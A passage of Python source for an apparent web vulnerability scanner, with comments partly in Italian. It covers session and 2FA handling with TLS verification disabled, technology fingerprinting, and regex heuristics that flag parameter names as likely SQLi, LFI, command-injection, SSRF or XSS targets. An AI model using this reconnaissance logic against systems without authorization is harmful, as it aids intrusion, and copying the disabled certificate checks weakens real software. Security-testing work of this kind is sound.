        if 'type="password"' not in response.text:
            logger.info("Login success: login form no longer present")
            return True

        # Method 5: Real verification - try to access site root
        try:
            from urllib.parse import urlparse, urlunparse
            parsed = urlparse(login_url)
            base_url = urlunparse((parsed.scheme, parsed.netloc, '/', '', '', ''))

            verify_response = self.session.get(base_url, timeout=10, allow_redirects=True)

            if 'login' not in verify_response.url.lower():
                logger.info(f"Login success: verified access to {verify_response.url}")
                return True
            else:
                logger.error(f"Login failed: redirected back to login page")
                return False
        except Exception as e:
            logger.warning(f"Could not verify login via base URL: {e}")

        return False

    def handle_2fa(self, config, login_response) -> bool:
        """Handle two-factor authentication"""
        twofa_url = config.get('2fa_url')
        twofa_field = config.get('2fa_field', 'code')
        twofa_code = config.get('2fa_code')

        if not twofa_url:
            # Try to detect 2FA page from login response
            if '2fa' in login_response.url.lower() or 'verify' in login_response.url.lower():
                twofa_url = login_response.url

        if not twofa_url or not twofa_code:
            self._log_auth_event('2fa_skipped',
                                {'error': 'missing 2fa_url or 2fa_code'}, success=False)
            logger.warning("2FA required but missing configuration")
            return False

        try:
            self._log_auth_event('2fa_attempt', {'url': twofa_url})

            twofa_data = {twofa_field: twofa_code}

            # Check for CSRF on 2FA page
            if self.csrf_token:
                twofa_data['csrf_token'] = self.csrf_token

            response = self.session.post(twofa_url, data=twofa_data, timeout=30, verify=False)

            if response.status_code in [200, 302]:
                self._log_auth_event('2fa_success', {}, success=True)
                logger.info("2FA authentication successful")
                return True
            else:
                self._log_auth_event('2fa_failed',
                                    {'status_code': response.status_code}, success=False)
                logger.error("2FA authentication failed")
                return False

        except Exception as e:
            self._log_auth_event('2fa_error', {}, success=False, error=str(e))
            logger.error(f"2FA error: {e}")
            return False

    def verify_session(self, verify_url: str = None) -> bool:
        """
        Verify that the session is still authenticated.

        Args:
            verify_url: URL to check authentication status

        Returns:
            True if authenticated, False otherwise
        """
        if not verify_url:
            return self.is_authenticated

        try:
            response = self.session.get(verify_url, timeout=15, verify=False)

            # Check if we got redirected to login page
            if 'login' in response.url.lower():
                self.is_authenticated = False
                return False

            # Check for common "not authenticated" indicators
            unauth_indicators = ['please log in', 'login required', 'session expired']
            for indicator in unauth_indicators:
                if indicator in response.text.lower():
                    self.is_authenticated = False
                    return False

            return True

        except Exception as e:
            logger.error(f"Session verification error: {e}")
            return False

    def get_auth_status(self) -> dict:
        """Get current authentication status"""
        return {
            'is_authenticated': self.is_authenticated,
            'auth_type': self.auth_type_used,
            'has_csrf_token': self.csrf_token is not None,
            'session_cookies': list(self.session.cookies.keys()) if self.session else []
        }


class TechnologyDetector:
    """Detect technologies, frameworks, and libraries used by the target"""
    
    def __init__(self):
        self.tech_signatures = {
            'cms': {
                'wordpress': {
                    'headers': ['X-Powered-By: WordPress'],
                    'paths': ['/wp-content/', '/wp-includes/', '/wp-admin/'],
                    'meta': ['generator.*wordpress', 'wp-'],
                    'cookies': ['wordpress_'],
                    'confidence': 0
                },
                'drupal': {
                    'headers': ['X-Generator: Drupal'],
                    'paths': ['/sites/default/', '/modules/', '/misc/drupal.js'],
                    'meta': ['generator.*drupal'],
                    'cookies': ['SESS'],
                    'confidence': 0
                },
                'joomla': {
                    'headers': ['X-Content-Encoded-By: Joomla'],
                    'paths': ['/components/', '/modules/', '/templates/', '/plugins/'],
                    'meta': ['generator.*joomla'],
                    'cookies': [],
                    'confidence': 0
                }
            },
            'languages': {
                'php': {
                    'headers': ['X-Powered-By: PHP', 'Server:.*PHP'],
                    'extensions': ['.php', '.php3', '.php4', '.php5', '.phtml'],
                    'cookies': ['PHPSESSID'],
                    'confidence': 0
                },
                'asp.net': {
                    'headers': ['X-Powered-By: ASP.NET', 'X-AspNet-Version'],
                    'extensions': ['.aspx', '.asp', '.asmx'],
                    'cookies': ['ASP.NET_SessionId'],
                    'confidence': 0
                },
                'java': {
                    'headers': ['X-Powered-By:.*Servlet', 'Server:.*Tomcat'],
                    'extensions': ['.jsp', '.do', '.action'],
                    'cookies': ['JSESSIONID'],
                    'confidence': 0
                },
                'python': {
                    'headers': ['Server:.*Python', 'X-Powered-By:.*Python'],
                    'extensions': ['.py'],
                    'cookies': [],
                    'confidence': 0
                }
            },
            'frameworks': {
                'laravel': {
                    'headers': [],
                    'cookies': ['laravel_session'],
                    'paths': ['/storage/', '/public/'],
                    'confidence': 0
                },
                'django': {
                    'headers': [],
                    'cookies': ['csrftoken', 'sessionid'],
                    'paths': ['/static/', '/media/'],
                    'confidence': 0
                },
                'spring': {
                    'headers': ['X-Application-Context'],
                    'paths': ['/actuator/', '/swagger-ui.html'],
                    'cookies': [],
                    'confidence': 0
                },
                'express': {
                    'headers': ['X-Powered-By: Express'],
                    'cookies': ['connect.sid'],
                    'paths': [],
                    'confidence': 0
                }
            },
            'servers': {
                'nginx': {
                    'headers': ['Server:.*nginx'],
                    'confidence': 0
                },
                'apache': {
                    'headers': ['Server:.*Apache'],
                    'confidence': 0
                },
                'iis': {
                    'headers': ['Server:.*IIS', 'X-Powered-By: ASP.NET'],
                    'confidence': 0
                }
            }
        }
    
    def detect(self, response, url):
        """Analyze response to detect technologies"""
        detected = {
            'cms': None,
            'language': None,
            'framework': None,
            'server': None,
            'javascript_libs': [],
            'headers': dict(response.headers),
            'cookies': list(response.cookies.keys())
        }
        
        # Check headers
        for category, technologies in self.tech_signatures.items():
            if category == 'javascript_libs':
                continue
                
            for tech, signatures in technologies.items():
                confidence = 0
                
                # Check headers
                if 'headers' in signatures:
                    for header_pattern in signatures['headers']:
                        for header, value in response.headers.items():
                            if re.search(header_pattern, f"{header}: {value}", re.I):
                                confidence += 40
                
                # Check cookies
                if 'cookies' in signatures:
                    for cookie_pattern in signatures['cookies']:
                        for cookie in response.cookies:
                            if cookie_pattern.lower() in cookie.name.lower():
                                confidence += 30
                
                # Check paths in HTML
                if 'paths' in signatures and response.text:
                    for path in signatures['paths']:
                        if path in response.text:
                            confidence += 20
                
                # Check meta tags
                if 'meta' in signatures and response.text:
                    soup = BeautifulSoup(response.text, 'html.parser')
                    for meta in soup.find_all('meta'):
                        meta_str = str(meta)
                        for pattern in signatures['meta']:
                            if re.search(pattern, meta_str, re.I):
                                confidence += 30
                
                # Check file extensions in URL
                if 'extensions' in signatures:
                    for ext in signatures['extensions']:
                        if url.endswith(ext):
                            confidence += 25
                
                # Update if this is the highest confidence for this category
                if confidence > 50:
                    if category in detected and detected[category]:
                        if confidence > self.tech_signatures[category][detected[category]]['confidence']:
                            detected[category] = tech
                            self.tech_signatures[category][tech]['confidence'] = confidence
                    else:
                        detected[category] = tech
                        self.tech_signatures[category][tech]['confidence'] = confidence
        
        # Detect JavaScript libraries
        detected['javascript_libs'] = self._detect_js_libs(response.text if response.text else "")
        
        return detected
    
    def _detect_js_libs(self, html):
        """Detect JavaScript libraries from HTML content"""
        js_libs = []
        
        patterns = {
            'jquery': r'jquery[.-]?([\d.]+)?\.?(min)?\.js',
            'angular': r'angular[.-]?([\d.]+)?\.?(min)?\.js',
            'react': r'react[.-]?([\d.]+)?\.?(min)?\.js',
            'vue': r'vue[.-]?([\d.]+)?\.?(min)?\.js',
            'bootstrap': r'bootstrap[.-]?([\d.]+)?\.?(min)?\.js',
            'lodash': r'lodash[.-]?([\d.]+)?\.?(min)?\.js',
            'moment': r'moment[.-]?([\d.]+)?\.?(min)?\.js'
        }
        
        for lib, pattern in patterns.items():
            if re.search(pattern, html, re.I):
                js_libs.append(lib)
        
        return js_libs


class ParameterNormalizer:
    """
    Normalizza i nomi dei parametri per migliorare pattern matching.

    Trasforma:
    - camelCase → snake_case (userId → user_id)
    - kebab-case → snake_case (user-id → user_id)
    - Rimuove prefissi/suffissi comuni (new_, old_, tmp_)
    - Rimuove numeri trailing (id1 → id, user2 → user)
    """

    COMMON_PREFIXES = [
        'new_', 'old_', 'tmp_', 'temp_', 'current_', 'prev_', 'next_',
        'src_', 'dst_', 'source_', 'dest_', 'target_',
        'input_', 'output_', 'in_', 'out_',
        'req_', 'res_', 'request_', 'response_',
    ]

    COMMON_SUFFIXES = [
        '_new', '_old', '_tmp', '_temp', '_current', '_prev', '_next',
        '_src', '_dst', '_source', '_dest', '_target',
        '_input', '_output', '_in', '_out',
        '_req', '_res', '_request', '_response',
        '_val', '_value', '_param', '_parameter',
    ]

    @staticmethod
    def normalize(param_name: str) -> str:
        """
        Normalizza un nome parametro per matching migliore.

        Returns: versione normalizzata del nome
        """
        if not param_name:
            return param_name

        # 1. Lowercase
        normalized = param_name.lower()

        # 2. camelCase → snake_case
        # userId → user_id, productId → product_id
        normalized = re.sub(r'([a-z])([A-Z])', r'\1_\2', normalized)
        normalized = normalized.lower()

        # 3. kebab-case → snake_case
        # user-id → user_id
        normalized = normalized.replace('-', '_')

        # 4. Rimuovi prefissi comuni
        for prefix in ParameterNormalizer.COMMON_PREFIXES:
            if normalized.startswith(prefix):
                normalized = normalized[len(prefix):]
                break  # Solo il primo prefisso

        # 5. Rimuovi suffissi comuni
        for suffix in ParameterNormalizer.COMMON_SUFFIXES:
            if normalized.endswith(suffix):
                normalized = normalized[:-len(suffix)]
                break

        # 6. Rimuovi numeri trailing (id1 → id, user2 → user)
        normalized = re.sub(r'\d+$', '', normalized)

        # 7. Rimuovi underscore multipli consecutivi
        normalized = re.sub(r'_+', '_', normalized)

        # 8. Rimuovi underscore iniziali/finali
        normalized = normalized.strip('_')

        return normalized

    @staticmethod
    def get_variants(param_name: str) -> list:
        """
        Genera varianti del parametro per matching flessibile.

        Returns: lista di varianti [originale, normalizzato, abbreviato, ...]
        """
        variants = [param_name]  # Originale

        # Normalizzato
        normalized = ParameterNormalizer.normalize(param_name)
        if normalized != param_name:
            variants.append(normalized)

        # Senza underscore (userid vs user_id)
        no_underscore = normalized.replace('_', '')
        if no_underscore not in variants:
            variants.append(no_underscore)

        # Prima parola (user_id → user)
        if '_' in normalized:
            first_part = normalized.split('_')[0]
            if len(first_part) > 2:  # Evita singole lettere
                variants.append(first_part)

        # Ultima parola (user_id → id)
        if '_' in normalized:
            last_part = normalized.split('_')[-1]
            if len(last_part) > 1:
                variants.append(last_part)

        return list(set(variants))  # Rimuovi duplicati


class ParameterAnalyzer:
    """
    Analyze parameters for vulnerability indicators.

    MIGLIORAMENTI v4.1:
    - Regex-based parameter matching invece di exact match
    - Fallback testing per parametri sconosciuti (XSS + SQLi di default)
    - Maggiore copertura tramite pattern flessibili
    """

    def __init__(self):
        # ===== REGEX PATTERNS invece di liste esatte =====
        # Patterns per SQL Injection - cattura variazioni come user_id, product_id, etc.
        self.sql_patterns = [
            # Primary keys e identificatori
            r'^id$', r'^.*_id$', r'^uid$', r'^user_id$', r'^userid$',
            r'^pid$', r'^product_id$', r'^item_id$', r'^post_id$',
            r'^order_id$', r'^invoice_id$', r'^ticket_id$',
            r'^.*id$',                  # ends with id (userid, categoryid)

            # User/Auth parameters
            r'^user$', r'^username$', r'^uname$', r'^login$',
            r'^email$', r'^mail$', r'^account$', r'^acc$',

            # Search/Filter/Query
            r'^name$', r'^search$', r'^q$', r'^query$', r'^keyword$',
            r'^order$', r'^sort$', r'^sortby$', r'^orderby$',
            r'^filter$', r'^where$', r'^group$', r'^groupby$',

            # Category/Type/Status
            r'^category$', r'^cat$', r'^type$', r'^status$',
            r'^state$', r'^level$', r'^priority$', r'^role$',
            r'^item$',

            # Keys/Codes
            r'^.*key$', r'^.*_key$', r'^.*code$', r'^.*_code$',
            r'^token$', r'^session$', r'^sess$',

            # Table/Column hints
            r'^table$', r'^column$', r'^field$', r'^param$',
            r'^value$', r'^val$', r'^data$',

            # Numeric patterns (likely IDs)
            r'^num$', r'^number$', r'^no$', r'^count$', r'^limit$',
            r'^offset$', r'^start$', r'^end$', r'^page$', r'^pagenum$',
            r'^pag$',
            r'^(year|month|day|date)$', # date params (often in queries)

            # E-commerce numeric params (often injectable)
            r'^(price|qty|quantity|amount|total|subtotal)$',

            # Range queries
            r'^(from|to|min|max|range|between)$',

            # Hierarchical relations
            r'^(parent|parent_id|child|child_id)$',
        ]

        # Patterns per File Inclusion (LFI/RFI)
        self.file_patterns = [
            # Direct file references
            r'^file$', r'^filename$', r'^fname$', r'^filepath$',
            r'^.*file$', r'^.*_file$', r'^.*File$',

            # Path parameters
            r'^path$', r'^filepath$', r'^dir$', r'^directory$',
            r'^folder$', r'^location$', r'^.*path$', r'^.*_path$',
            r'^pathname$',

            # Include/Template (content is a classic file-include param, e.g.
            # testfire's index.jsp?content=inside_contact.htm)
            r'^page$', r'^include$', r'^require$', r'^inc$',
            r'^template$', r'^tmpl$', r'^view$', r'^layout$',
            r'^theme$', r'^skin$', r'^style$',
            r'^tpl$', r'^content$',

            # Module loading
            r'^module$', r'^plugin$', r'^addon$', r'^ext$',

            # Document/Download
            r'^doc$', r'^document$', r'^download$', r'^dl$',
            r'^attachment$', r'^attach$', r'^asset$',

            # Load/Read operations
            r'^load$', r'^read$', r'^open$', r'^get$',
            r'^fetch$', r'^retrieve$', r'^show$', r'^display$',

            # Image/Media (can be LFI vectors)
            r'^img$', r'^image$', r'^photo$', r'^picture$',
            r'^media$', r'^resource$', r'^src$', r'^source$',

            # Config/Language files
            r'^config$', r'^conf$', r'^cfg$', r'^ini$',
            r'^lang$', r'^language$', r'^locale$', r'^l10n$',

            # Log/Report/Export files
            r'^log$', r'^logfile$', r'^logpath$',
            r'^report$', r'^export$', r'^output$',

            # Backup files
            r'^backup$', r'^bak$', r'^snapshot$', r'^dump$',

            # URL/URI (RFI indicators)
            r'^url$', r'^uri$', r'^link$', r'^href$',
            r'^redirect$', r'^redir$', r'^goto$', r'^next$',
        ]

        # Patterns per Command Injection (RCE)
        self.cmd_patterns = [
            r'^(cmd|command|exec|execute)$',  # command params
            r'^(ping|host|ip|target|domain)$',  # network test params
            r'^(system|shell|run|proc)$',  # system params
            r'^(func|function|do|action)$',  # action params
            r'^(daemon|service|process)$',  # service params
            r'.*cmd$',                  # ends with 'cmd'
            r'^(eval|code)$',           # eval params

            # Temporal params (often passed to sleep/timeout commands)
            r'^(timeout|sleep|delay|wait)$',

            # Network params (passed to ping/nslookup/dig)
            r'^(server|addr|address|hostname)$',
            r'^(nslookup|dig|traceroute|netstat)$',
        ]

        # Patterns per XXE
        self.xxe_patterns = [
            # Explicit XML
            r'^xml$', r'^xmldata$', r'^xmlinput$', r'^xmlcontent$',
            r'.*xml$', r'.*_xml$', r'.*XML$',

            # SOAP/WSDL
            r'^soap$', r'^wsdl$', r'^envelope$', r'^message$',

            # NOTE: generic text names (data/input/payload/body/content/request)
            # were REMOVED — they are not XML-specific, so predicting XXE on them
            # was pure wasted testing (and the reflection FP source on testfire's
            # ?content=). XXE on a non-XML name now needs an XML Content-Type
            # (handled by analyze_parameter STEP 5's content_type check).

            # Config (spesso XML)
            r'^config$', r'^configuration$', r'^conf$', r'^cfg$',
            r'^settings$', r'^preferences$', r'^prefs$',

            # Feed/RSS (XML-based)
            r'^feed$', r'^rss$', r'^atom$', r'^sitemap$',

            # API/RPC
            r'^api$', r'^rpc$', r'^xmlrpc$', r'^method$',

            # Document formats (can be XML)
            r'^doc$', r'^document$', r'^svg$', r'^xsl$', r'^xslt$',
        ]

        # Patterns per SSTI
        self.ssti_patterns = [
            # Template files
            r'^template$', r'^tpl$', r'^tmpl$', r'^.*template$',
            r'^.*_template$', r'^.*Template$',

            # Rendering
            r'^render$', r'^view$', r'^layout$', r'^page$',
            r'^content$', r'^body$', r'^html$',

            # Template engines
            r'^engine$', r'^theme$', r'^skin$', r'^style$',
            r'^jinja$', r'^twig$', r'^blade$', r'^mustache$',
            r'^handlebars$', r'^velocity$', r'^freemarker$',

            # Output formatting (can use templates)
            r'^format$', r'^output$', r'^display$', r'^show$',
            r'^message$', r'^msg$', r'^text$', r'^data$',

            # Email templates
            r'^email$', r'^mail$', r'^subject$', r'^mailbody$',
            r'^email_template$', r'^mail_template$',

            # Expressions (direct eval context)
            r'^expr$', r'^expression$', r'^eval$', r'^code$',
            r'^snippet$', r'^fragment$',

            # Preview/Draft (rendered with template engine)
            r'^preview$', r'^draft$', r'^compose$',

            # Placeholder/Default (values rendered in templates)
            r'^placeholder$', r'^default$', r'^fallback$',
            r'^greeting$', r'^welcome$', r'^banner$',
        ]

        # Patterns per Open Redirect
        self.redirect_patterns = [
            r'^(url|uri|link|href)$',   # URL params
            r'^(redirect|redir|return|ret)$',  # redirect params
            r'^(next|continue|goto|to|dest|destination)$',  # navigation
            r'^(callback|success|error|back)$',  # callback URLs
            r'.*url$',                  # ends with 'url'
            r'.*_uri$',                 # ends with '_uri'
        ]

        # CRLF Injection patterns (HTTP Response Splitting)
        self.crlf_patterns = [
            # URL/Redirect parameters (CRLF comune qui)
            r'^url$', r'^uri$', r'^redirect$', r'^redir$',
            r'^location$', r'^goto$', r'^next$', r'^return$',
            r'^returnurl$', r'^returnUrl$', r'^backurl$',

            # Header manipulation
            r'^header$', r'^headers$', r'^.*header.*',
            r'^referer$', r'^referrer$', r'^origin$',

            # Email headers (CRLF in email injection)
            r'^to$', r'^from$', r'^cc$', r'^bcc$',
            r'^subject$', r'^message$', r'^body$',

            # Cookie manipulation
            r'^cookie$', r'^cookies$', r'^.*cookie.*',
            r'^session$', r'^sessionid$',

            # Generic output that might become headers
            r'^output$', r'^response$', r'^data$',
            r'^content$', r'^text$',
        ]

        # XPath Injection patterns
        self.xpath_patterns = [
            # XML/XPath parameters
            r'^xpath$', r'^query$', r'^xquery$', r'^xpathquery$',
            r'^xml$', r'^xmlquery$', r'^xmlsearch$',

            # Search in XML data
            r'^search$', r'^find$', r'^lookup$', r'^select$',
            r'^filter$', r'^where$', r'^criteria$',

            # User/Authentication (XPath in XML auth)
            r'^user$', r'^username$', r'^login$', r'^email$',
            r'^password$', r'^pass$', r'^pwd$',

            # Generic query/data
            r'^q$', r'^query$', r'^data$', r'^input$',
            r'^value$', r'^val$', r'^term$',
        ]

        # Patterns per LDAP Injection
        self.ldap_patterns = [
            r'^(username|user|uid|login)$',  # username params
            r'^(cn|dn|ou|dc)$',         # LDAP specific
            r'^(ldap|filter|search)$',  # LDAP search
            r'.*_dn$',                  # ends with '_dn'
        ]

        # Patterns per SSRF (Server-Side Request Forgery)
        self.ssrf_patterns = [
            # URL/URI params (primary SSRF vectors)
            r'^(url|uri|href|link|src|source)$',
            r'^(dest|destination|target|site|website)$',

            # Fetch/Load/Read operations (server-side fetching)
            r'^(fetch|load|read|open|get|retrieve)$',
            r'^(callback|webhook|hook|notify|ping)$',

            # Proxy/Forward (request proxying)
            r'^(proxy|forward|redirect|redir)$',
            r'^(next|return|continue|goto)$',

            # API/Endpoint params
            r'^(api|endpoint|host|domain|server)$',
            r'^(feed|rss|atom|import|export)$',

            # Image/Resource loading from URL
            r'^(avatar|icon|logo|image_url|img_url)$',
            r'^(preview|screenshot|thumbnail|thumb)$',

            # Suffixed patterns
            r'.*_url$', r'.*_uri$', r'.*_link$',
            r'.*_src$', r'.*_source$', r'.*_endpoint$',
        ]

        # Patterns per NoSQL Injection
        self.nosqli_patterns = [
            # ID/query params (common in MongoDB apps)
            r'^(id|_id|objectid|oid)$',
            r'^(user|username|email|login)$',

            # Query/Filter/Search
            r'^(query|filter|search|find|match|where|lookup)$',

            # MongoDB-specific field names
            r'^(collection|aggregate|pipeline|projection)$',
            r'^(selector|condition|criteria|expr)$',

            # JSON-based params (often NoSQL targets)
            r'^(json|data|body|payload|request)$',

            # Suffixed patterns
            r'.*_query$', r'.*_filter$', r'.*_search$',
        ]

        # XSS-prone parameter names (often reflected)
        self.xss_reflection_patterns = [
            # Search/Input
            r'^q$', r'^query$', r'^search$', r'^s$', r'^keyword$',
            r'^term$', r'^terms$', r'^find$',

            # User input
            r'^name$', r'^title$', r'^msg$', r'^message$',
            r'^comment$', r'^text$', r'^content$', r'^body$',
            r'^description$', r'^desc$', r'^bio$', r'^about$',

            # Reflection contexts
            r'^error$', r'^err$', r'^warning$', r'^info$',
            r'^callback$', r'^cb$', r'^jsonp$',
            r'^debug$', r'^trace$', r'^log$',

            # URL/Navigation
            r'^url$', r'^link$', r'^redirect$', r'^redir$',
            r'^next$', r'^return$', r'^returnurl$', r'^back$',

            # Generic input fields
            r'^input$', r'^value$', r'^val$', r'^data$',
            r'^param$', r'^parameter$', r'^arg$', r'^v$',
        ]

        # CSRF-sensitive actions (state-changing operations)
        self.csrf_action_patterns = [
            # Password/Account changes
            r'^password', r'^.*password.*', r'^pwd$', r'^newpwd$',
            r'^email$', r'^newemail$', r'^.*email.*change.*',

            # User management
            r'^delete', r'^.*delete.*', r'^remove', r'^.*remove.*',
            r'^update', r'^.*update.*', r'^edit', r'^.*edit.*',
            r'^create', r'^.*create.*', r'^add', r'^.*add.*',

            # Money/Payment
            r'^amount$', r'^transfer$', r'^payment$', r'^pay$',
            r'^withdraw$', r'^deposit$', r'^send$',

            # Permissions/Access
            r'^role$', r'^.*role.*', r'^permission', r'^.*permission.*',
            r'^admin$', r'^privilege', r'^access',

            # Actions
            r'^action$', r'^submit$', r'^confirm$', r'^execute$',
        ]

        # ===== COMPOUND PATTERNS (parametri con multiple parole) =====
        # Catturano parametri come "user_search_query", "product_id_list"

        # SQL Injection - compound patterns
        self.sql_compound_patterns = [
            r'.*search.*query', r'.*search.*term', r'.*search.*keyword',
            r'.*user.*id', r'.*product.*id', r'.*item.*id', r'.*order.*id',
            r'.*list.*id', r'.*ids$',  # multiple IDs
            r'.*filter.*', r'.*where.*', r'.*having.*',
            r'.*sort.*by', r'.*order.*by', r'.*group.*by',
            r'.*_by$',                  # generic sort_by, filter_by, order_by
            r'.*_list$', r'.*_array$',  # params passed to IN clause
        ]

        # LFI - compound patterns
        self.lfi_compound_patterns = [
            r'.*file.*path', r'.*file.*name', r'.*file.*location',
            r'.*upload.*file', r'.*download.*file', r'.*attach.*file',
            r'.*include.*file', r'.*require.*file',
            r'.*template.*file', r'.*config.*file',
            r'.*image.*path', r'.*media.*path', r'.*resource.*path',
            r'.*_dir$', r'.*_folder$', r'.*_root$',  # directory suffixes
            r'.*log.*', r'.*backup.*',                 # log/backup file references
        ]

        # XSS - compound patterns
        self.xss_compound_patterns = [
            r'.*search.*', r'.*query.*', r'.*keyword.*',
            r'.*name.*', r'.*title.*', r'.*message.*',
            r'.*comment.*', r'.*description.*',
            r'.*error.*message', r'.*success.*message',
            r'.*callback.*url', r'.*redirect.*url',
        ]

        # ===== TYPO e ABBREVIAZIONI comuni =====
        self.sql_typo_patterns = [
            # Typo comuni su 'user'
            r'^usr$', r'^usrname$', r'^usename$',

            # Typo su 'email'
            r'^emai$', r'^emial$', r'^e-mail$',

            # Typo su 'search'
            r'^seach$', r'^serch$', r'^srch$',

            # Typo su 'password'
            r'^pasword$', r'^passw$', r'^passwd$', r'^pswd$', r'^pass$',

            # Abbreviazioni comuni
            r'^uid$', r'^usr$', r'^pwd$', r'^psw$',
            r'^cat$', r'^pg$', r'^idx$', r'^cnt$',
            r'^num$', r'^no$', r'^nr$',
        ]

        self.lfi_typo_patterns = [
            # Typo su 'file'
            r'^fle$', r'^fil$', r'^filee$',

            # Typo su 'path'
            r'^paht$', r'^pth$', r'^pah$',

            # Typo su 'page'
            r'^pge$', r'^pag$', r'^pg$',

            # Typo su 'include'
            r'^includ$', r'^inc$', r'^incl$',

            # Typo su 'template'
            r'^templete$', r'^templ$', r'^tpl$', r'^tmpl$',
        ]

        # Compile all patterns for efficiency
        self._compiled_patterns = {
            'sqli': [re.compile(p, re.IGNORECASE) for p in self.sql_patterns],
            'sqli_compound': [re.compile(p, re.IGNORECASE) for p in self.sql_compound_patterns],
            'sqli_typo': [re.compile(p, re.IGNORECASE) for p in self.sql_typo_patterns],
            'lfi': [re.compile(p, re.IGNORECASE) for p in self.file_patterns],
            'lfi_compound': [re.compile(p, re.IGNORECASE) for p in self.lfi_compound_patterns],
            'lfi_typo': [re.compile(p, re.IGNORECASE) for p in self.lfi_typo_patterns],
            'rce': [re.compile(p, re.IGNORECASE) for p in self.cmd_patterns],
            'xxe': [re.compile(p, re.IGNORECASE) for p in self.xxe_patterns],
            'ssti': [re.compile(p, re.IGNORECASE) for p in self.ssti_patterns],
            'open_redirect': [re.compile(p, re.IGNORECASE) for p in self.redirect_patterns],
            'crlf': [re.compile(p, re.IGNORECASE) for p in self.crlf_patterns],
            'xpath': [re.compile(p, re.IGNORECASE) for p in self.xpath_patterns],
            'ldapi': [re.compile(p, re.IGNORECASE) for p in self.ldap_patterns],
            'ssrf': [re.compile(p, re.IGNORECASE) for p in self.ssrf_patterns],
            'nosqli': [re.compile(p, re.IGNORECASE) for p in self.nosqli_patterns],
            'xss_reflection': [re.compile(p, re.IGNORECASE) for p in self.xss_reflection_patterns],
            'xss_compound': [re.compile(p, re.IGNORECASE) for p in self.xss_compound_patterns],
            'csrf_action': [re.compile(p, re.IGNORECASE) for p in self.csrf_action_patterns],
        }

    def _matches_pattern(self, param_name: str, vuln_type: str) -> bool:
        """
        Check if parameter name matches any pattern for given vulnerability type.

        Uses parameter normalization for better matching:
        - userId, user_id, user-id → all match 'user' or 'id' patterns
        - oldPassword, old_password → match 'password' pattern
        """
        patterns = self._compiled_patterns.get(vuln_type, [])

        # Test original name
        for pattern in patterns:
            if pattern.match(param_name):
                return True

        # Test normalized variants
        variants = ParameterNormalizer.get_variants(param_name)
        for variant in variants:
            if variant == param_name:
                continue  # Already tested
            for pattern in patterns:
                if pattern.match(variant):
                    return True

        return False

    def analyze_parameter(self, param_name, param_value, response_text, content_type=""):
        """
        Analyze a parameter for vulnerability indicators.

        PRIORITÀ INTELLIGENTE:
        1. Se il valore è riflesso nella risposta → XSS ha priorità massima
        2. Pattern matching per identificare vulnerabilità specifiche
        3. FALLBACK: parametri sconosciuti testati con XSS + SQLi base
        """
        vulnerabilities = []
        param_name_lower = param_name.lower()
        param_value_str = str(param_value) if param_value else ""
        matched_any_pattern = False

        # ===== STEP 1: Check for reflection (PRIORITÀ XSS) =====
        has_reflection = False
        reflection_context = None

        # Empty string is falsy in Python, but add explicit len() check for clarity:
        # empty param values (common in form inputs) would match everywhere via `"" in text`
        if param_value_str and len(param_value_str) > 0 and response_text and param_value_str in response_text:
            reflection_context = self._get_reflection_context(param_value_str, response_text)
            if reflection_context:
                has_reflection = True
                matched_any_pattern = True
                # XSS con alta confidenza se c'è reflection in contesto HTML/attributo
                confidence = 90 if reflection_context in ['html', 'attribute'] else 70
                vulnerabilities.append({
                    'type': 'xss',
                    'confidence': confidence,
                    'context': reflection_context,
                    'evidence': f'Parameter value reflected in {reflection_context} context',
                    'priority': 1  # Massima priorità
                })

        # ===== STEP 2: SQL Injection - REGEX MATCHING =====
        sqli_matched = self._matches_pattern(param_name, 'sqli')
        sqli_compound = self._matches_pattern(param_name, 'sqli_compound')
        sqli_typo = self._matches_pattern(param_name, 'sqli_typo')

        if sqli_matched or sqli_compound or sqli_typo:
            matched_any_pattern = True
            # Typo e compound hanno confidence leggermente più bassa (più generici)
            if sqli_matched:
                confidence = 70
                context = 'database_parameter'
            elif sqli_typo:
                confidence = 62
                context = 'database_typo_parameter'
            else:  # compound
                confidence = 60
                context = 'database_compound_parameter'

            vulnerabilities.append({
                'type': 'sqli',
                'confidence': confidence,
                'context': context,
                'evidence': f'Parameter name matches SQL pattern: {param_name}',
                'priority': 2
            })

        # ===== STEP 3: File Inclusion (LFI) - REGEX MATCHING =====
        lfi_matched = self._matches_pattern(param_name, 'lfi')
        lfi_compound = self._matches_pattern(param_name, 'lfi_compound')
        lfi_typo = self._matches_pattern(param_name, 'lfi_typo')

        if lfi_matched or lfi_compound or lfi_typo:
            matched_any_pattern = True

            if lfi_matched:
                # BOOST: 'file' parameter is VERY high confidence for LFI
                if param_name_lower == 'file':
                    confidence = 85  # Higher than default 70
                    context = 'critical_file_parameter'
                else:
                    confidence = 70
                    context = 'file_parameter'
            elif lfi_typo:
                confidence = 58
                context = 'file_typo_parameter'
            else:  # compound
                confidence = 55
                context = 'file_compound_parameter'

            # 'page' ha confidenza minore
            if param_name_lower == 'page':
                confidence = 50

            vulnerabilities.append({
                'type': 'lfi',
                'confidence': confidence,
                'context': context,
                'evidence': f'Parameter name matches file pattern: {param_name}',
                'priority': 2 if confidence >= 70 else 3
            })

        # ===== STEP 4: Command Injection (RCE) - REGEX MATCHING =====
        if self._matches_pattern(param_name, 'rce'):
            matched_any_pattern = True
            vulnerabilities.append({
                'type': 'rce',
                'confidence': 70,
                'context': 'command_parameter',
                'evidence': f'Parameter name matches command pattern: {param_name}',
                'priority': 2
            })

        # ===== STEP 5: XXE - REGEX MATCHING + Content-Type =====
        if self._matches_pattern(param_name, 'xxe') or 'xml' in content_type.lower():
            matched_any_pattern = True
            vulnerabilities.append({
                'type': 'xxe',
                'confidence': 60,
                'context': 'xml_parameter',
                'evidence': f'Parameter appears to accept XML data: {param_name}',
                'priority': 3
            })

        # ===== STEP 6: SSTI - REGEX MATCHING (solo senza reflection) =====
        if self._matches_pattern(param_name, 'ssti') and not has_reflection:
            matched_any_pattern = True
            vulnerabilities.append({
                'type': 'ssti',
                'confidence': 50,
                'context': 'template_parameter',
                'evidence': f'Parameter name matches template pattern: {param_name}',
                'priority': 3
            })

        # ===== STEP 7: Open Redirect - REGEX MATCHING =====
        if self._matches_pattern(param_name, 'open_redirect'):
            matched_any_pattern = True
            vulnerabilities.append({
                'type': 'open_redirect',
                'confidence': 60,
                'context': 'redirect_parameter',
                'evidence': f'Parameter name matches redirect pattern: {param_name}',
                'priority': 3
            })

        # ===== STEP 8: LDAP Injection - REGEX MATCHING =====
        if self._matches_pattern(param_name, 'ldapi'):
            matched_any_pattern = True
            vulnerabilities.append({
                'type': 'ldapi',
                'confidence': 40,
                'context': 'authentication_parameter',
                'evidence': f'Parameter name matches auth pattern: {param_name}',
